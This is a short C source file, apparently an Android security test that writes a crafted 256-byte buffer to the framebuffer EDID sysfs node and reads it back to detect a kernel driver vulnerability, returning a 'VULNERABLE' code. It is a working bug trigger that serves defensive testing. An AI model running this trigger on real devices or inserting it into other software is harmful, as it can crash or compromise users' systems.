/**
 * Copyright (C) 2018 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions vand
 * limitations under the License.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>
#define VULNERABLE 113

int main()
{
  const char buf[256] = "0000000000000000000000000000000000000000000000000000000000000000"
                        "0000000000000000000000000000000000000000000000000000000000000000"
                        "0000000000000000000000000000000000000000000000000000000000000000"
                        "0000000000000000000000000000000000000000000000000000000000007F00";
  char outbuf[4096] = { 0 };
  int edid = open("/sys/devices/virtual/graphics/fb1/edid", O_RDWR);
  lseek(edid, 0, SEEK_SET);
  write(edid, buf, 256);
  lseek(edid, 0, SEEK_SET);
  int outchrs = read(edid, outbuf, 4096);
  if (outchrs < 0)
    perror("READ FAILED");
  else
    return VULNERABLE;
}
